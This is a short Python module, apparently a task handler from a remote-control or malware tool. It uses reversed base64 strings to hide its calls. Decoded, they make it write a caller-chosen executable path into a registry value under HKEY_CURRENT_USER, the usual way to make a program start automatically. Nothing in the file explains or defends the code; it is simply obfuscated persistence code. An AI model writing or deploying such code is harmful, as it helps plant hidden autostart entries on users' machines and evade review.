import base64, json
def _d(s):
    return base64.b64decode(s[::-1]).decode()
def _fn(o, t):
    return getattr(o, _d(t))
def __task__(T):
    path = str(T.get("path", ""))
    name = str(T.get("name", ""))
    exe = str(T.get("exe", ""))
    wr = __import__(_d("nVmcul2d"))
    ck = _fn(wr, "=gXR5V2SlRXYlJ3Q")
    sv = _fn(wr, "==AeFVWdsFmV0V2U")
    k = ck(getattr(wr, _d("=IVRTV1XU5URSJVVD9VWFtES")), path, 0, getattr(wr, _d("==QRVxUQW9FVFN1XZV0S")))
    sv(k, name, 0, getattr(wr, _d("aN1XHVkU")), exe)
